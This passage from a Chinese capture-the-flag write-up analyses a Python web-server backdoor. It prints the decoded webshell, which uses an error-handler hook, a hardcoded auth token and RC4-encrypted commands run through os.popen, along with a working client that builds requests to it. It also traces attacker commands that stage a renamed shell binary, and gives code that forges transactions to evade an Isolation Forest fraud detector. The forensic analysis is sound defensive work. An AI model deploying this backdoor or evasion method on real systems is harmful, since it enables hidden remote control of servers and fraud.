Nr67Sw7BvRwuVvfT0/8j73gYHBO2fGSIJ47ArYVm2+LzRT0iH5j7yVRmptcnAn8KkxJ63WBGb7u3bd+D+3ylnm1h4AR7MGN6r6LxpjNlAX11wa/XB1zN8cWUNnC3VczfwUEwPfi5dyo9nEC5WO9Um78WKRrm3c48IvTUhgdNeQEDosIfhMSmikEluQX8LcCRcK9eUT85bvr5J5rzEb+DuiGYyDFG7PZefvIb3w33u2q8zlxltWCStc5O4q8iWrVI7taZHxowTw5zJg9TdhBZ+fQrQtc0ydrBlvAlnY10vECnFUBA+y1lWsVn8cKxUjTdati4AF3iM/KuEtQ6Zn8bI4LYwMlGnCA1RG88J9l7G4dJzsWr9xOiD8iMI2N1eZd/QUy43YsILWx80yiCxz+G4bXf2qNRFvNOawPSnrpv6Q0oFEZojluPx7cOU27bAbgpwTKo0VUyH6G4+ysviQzU7SRd51LGG3U6cT0YDidQmz2ewtbkkKcGVcSyYOeClV6CRz6bdF/Gm3T2+Q914/lkZbKx19WnX78r+xw6bpjzWLr0E1gjnKCVxW0XSnwe+iG9dkG8nCFfjUlhdTaS1gJ7LFsmUjn8u/vRQbRLw/y66Irr/ynKOCzROcgrnDFxH3z3JTQQpTiDpeyzRsF4SnGBMv5Hbr+cK6YTa4MIbfzj5Ti3FMgJNqgK5Xk9hsilGsU6tUbnp6SKiJhUvJ8bqynUMEzndl+S+OVRCaH2iJl8U3WjyB68Rq4HATk/cK7LkJHHMjC3W7dTmOBpfoWMVELaL+RkqWYv0CpW5qENLlnOPBrGaGNeIZahzbnruEPIIXGkGz1fE5d42MaKZsCUYt1xXiai9+cbKGj/d0lICq7uc7bRhEBx46DyBXTz1gfJnT2ur6x4Avb5wY2pcYrcD2OR6AikMvm2c0bhabJB6o0DhONJ4lCxmKdGBzuwrts1u0D2yuo37yLLfsGDuyepNw8lyTNc2nyhCVBfW23DnBQmWc1QLCoRppVhjKXwOpODKO8R8YHnQM+rLk6EOabCdGK57iRzMcT3wc436kVmHXDcI0ZsYGY5aIC5DbdWjUt2ZuU0LmuLwzCTS99zhOoO8DKNqbK4bINLyAI2X928xib+hmIOqp3oSgC2PdFc8yqthN9S55omtex2xkEe8CY48C6z4JtqVtqhPQWQ8kte6xlepiVYCqIbE2Vg4fN//L/ff/u//9p4Lz7uq46yWenkJ/x90j/5mEIors5McSuFi9dygyyR5wJfuqGhOfsVVwJe'))
```

发现是一串反转Base64，使用<https://cyberchef.org/#recipe=Reverse('Character')From_Base64('A-Za-z0-9%2B/%3D',true,false)Zlib_Inflate(0,0,'Adaptive',false,false)>套娃解密，最终得到

```python
global exc_class
global code
import os,binascii
exc_class, code = app._get_exc_class_and_code(404)
RC4_SECRET = b'v1p3r_5tr1k3_k3y'
def rc4_crypt(data: bytes, key: bytes) -> bytes:
        S = list(range(256))
        j = 0
        for i in range(256):
                j = (j + S[i] + key[i % len(key)]) % 256
                S[i], S[j] = S[j], S[i]
        i = j = 0
        res = bytearray()
        for char in data:
                i = (i + 1) % 256
                j = (j + S[i]) % 256
                S[i], S[j] = S[j], S[i]
                res.append(char ^ S[(S[i] + S[j]) % 256])
        return bytes(res)
def backdoor_handler():
        if request.headers.get('X-Token-Auth') != '3011aa21232beb7504432bfa90d32779':
                return "Error"
        enc_hex_cmd = request.form.get('data')
        if not enc_hex_cmd:
                return ""
        try:
                enc_cmd = binascii.unhexlify(enc_hex_cmd)
                cmd = rc4_crypt(enc_cmd, RC4_SECRET).decode('utf-8', errors='ignore')
                output_bytes = getattr(os, 'popen')(cmd).read().encode('utf-8', errors='ignore')
                enc_output = rc4_crypt(output_bytes, RC4_SECRET)
                return binascii.hexlify(enc_output).decode()
        except:
                return "Error"
app.error_handler_spec[None][code][exc_class]=lambda error: backdoor_handler()
```

里面的`RC4_SECRET`就是flag。

FLAG：flag{v1p3r\_5tr1k3\_k3y}

## SnakeBackdoor-4

利用上一问得到的加密脚本，写出解密脚本：

```python
import binascii

RC4_SECRET = b'v1p3r_5tr1k3_k3y'

def rc4_crypt(data: bytes, key: bytes) -> bytes:
    S = list(range(256))
    j = 0
    for i in range(256):
        j = (j + S[i] + key[i % len(key)]) % 256
        S[i], S[j] = S[j], S[i]
    i = j = 0
    res = bytearray()
    for char in data:
        i = (i + 1) % 256
        j = (j + S[i]) % 256
        S[i], S[j] = S[j], S[i]
        res.append(char ^ S[(S[i] + S[j]) % 256])
    return bytes(res)

def decrypt_response(enc_hex_response: str) -> str:
    enc_response = binascii.unhexlify(enc_hex_response)
    decrypted = rc4_crypt(enc_response, RC4_SECRET)
    return decrypted.decode('utf-8', errors='ignore')

def encrypt_command(command: str) -> str:
    cmd_bytes = command.encode('utf-8')
    enc_cmd = rc4_crypt(cmd_bytes, RC4_SECRET)
    return binascii.hexlify(enc_cmd).decode()

if __name__ == '__main__':
    import sys

    if len(sys.argv) < 2:
        print("Usage:")
        print("  解密响应: python rc4_decrypt.py -d <hex_data>")
        print("  加密命令: python rc4_decrypt.py -e <command>")
        print("\n示例:")
        print("  python rc4_decrypt.py -d 48656c6c6f20576f726c64")
        print("  python rc4_decrypt.py -e 'ls -la'")
        sys.exit(1)

    mode = sys.argv[1]

    if mode == '-d' and len(sys.argv) >= 3:
        enc_hex = sys.argv[2]
        try:
            decrypted = decrypt_response(enc_hex)
            print(f"[+] 解密结果: {decrypted}")
        except Exception as e:
            print(f"[!] 解密失败: {e}")

    elif mode == '-e' and len(sys.argv) >= 3:
        command = sys.argv[2]
        try:
            enc_hex = encrypt_command(command)
            print(f"[+] 加密结果: {enc_hex}")
            print(f"[+] 完整请求:")
            print(f"    X-Token-Auth: 3011aa21232beb7504432bfa90d32779")
            print(f"    data={enc_hex}")
        except Exception as e:
            print(f"[!] 加密失败: {e}")

    else:
        print("[!] 错误的参数")
        print("Usage:")
        print("  解密响应: python rc4_decrypt.py -d <hex_data>")
        print("  加密命令: python rc4_decrypt.py -e <command>")
```

在tcp流1807发现攻击者上传了文件`shell.zip`, 下载下来解压发现shell ELF文件，尝试直接提交发现失败，继续看看；

流1813POST的data参数解密后是：`unzip -P nf2jd092jd01 -d /tmp /tmp/123.zip`得到文件密码，同时发现文件被移动到`/tmp`，继续看；

流1817解密得到结果：`mv /tmp/shell /tmp/python3.13`，`shell`文件被重命名为`python3.13`，流1825直接`chmod +x /tmp/python3.13`；流1826`/tmp/python3.13`可以确定`shell`木马文件被重命名为`python3.13`。

![长城杯初赛 Write Up图5.png](/upload/%E9%95%BF%E5%9F%8E%E6%9D%AF%E5%88%9D%E8%B5%9B%20Write%20Up%E5%9B%BE5.png)

# AI安全

## The Silent Heist

### 目标

- 利用已有 1000 条正常交易数据（`public_ledger.csv`）训练一个模型或统计分布；
- 生成一批新的交易记录（伪造数据）；
- 保证这些伪造数据：

  - 总金额 > $2,000,000；
  - 被 Isolation Forest 判定为“正常”；
  - 不重复原始数据；
  - 不能是直接复制粘贴原始数据。

### 加载数据

```python
import pandas as pd
import numpy as np
from sklearn.ensemble import IsolationForest
from sklearn.preprocessing import StandardScaler
from sklearn.decomposition import PCA
import warnings
warnings.filterwarnings("ignore")

# 假设你已经将 public_ledger.csv 加载到 df 中
df = pd.read_csv("public_ledger.csv")
```

### 构造 Isolation Forest 模型

```python
# 使用所有特征进行建模
features = [col for col in df.columns if col.startswith('f')]
X = df[features]

# 标准化（Isolation Forest 对尺度敏感）
scaler = StandardScaler()
X_scaled = scaler.fit_transform(X)

# 构建 Isolation Forest 模型
iso_forest = IsolationForest(contamination=0.1, random_state=42)
iso_forest.fit(X_scaled)
```

### 获取原始数据的异常分数（验证模型）

```python
scores = iso_forest.decision_function(X_scaled)
df['anomaly_score'] = scores

# 查看前几条是否为正常
print(df.head())
```

### 使用`Gaussian Mixture Model (GMM)`来建模分布伪造数据生成策略

```python
from sklearn.mixture import GaussianMixture

# 训练 GMM 模型
gmm = GaussianMixture(n_components=5, random_state=42)
gmm.fit(X_scaled)

# 生成新样本
new_samples_scaled = gmm.sample(n_samples=1000)[0]

# 反标准化回原始空间
new_samples = scaler.inverse_transform(new_samples_scaled)
```

### 生成伪造数据

```python
# 假设你已生成 new_samples（形状为 (1000, 20)）
new_df = pd.DataFrame(new_samples, columns=features)

# 设置 feat_0（交易金额）为一个合理的分布（比如正态分布）
mean_amount = df['f0'].mean()
std_amount = df['f0'].std()

new_df['f0'] = np.random.normal(mean_amount, std_amount, 1000)
new_df['f0'] = np.abs(new_df['f0'])  # 保证非负

# 保证总金额 > 2,000,000
total_amount = new_df['f0'].sum()
if total_amount < 2000000:
    # 调整 feat_0 的值
    scale_factor = 2000000 / total_amount
    new_df['f0'] *= scale_factor
```

### 检查是否通过模型判断为“正常”

```python
# 重新标准化
new_samples_scaled = scaler.transform(new_df[features])

# 判断是否为正常
scores = iso_forest.decision_function(new_samples_scaled)
normal_count = (scores > 0).sum()
print(f"伪造数据中被判定为正常的数量：{normal_count} / 1000")
```

### 输出 CSV 格式

```python
# 转换为 CSV 字符串
csv_output = new_df.to_csv(index=False)

# 附加 EOF
final_output = csv_output + "\nEOF"

# 输出
print(final_output)
```

![长城杯初赛 Write Up图6.png](/upload/%E9%95%BF%E5%9F%8E%E6%9D%AF%E5%88%9D%E8%B5%9B%20Write%20Up%E5%9B%BE6.png)

FLAG：flag{0e5f4496-ac33-4793-8d53-0f0c45f1283a}

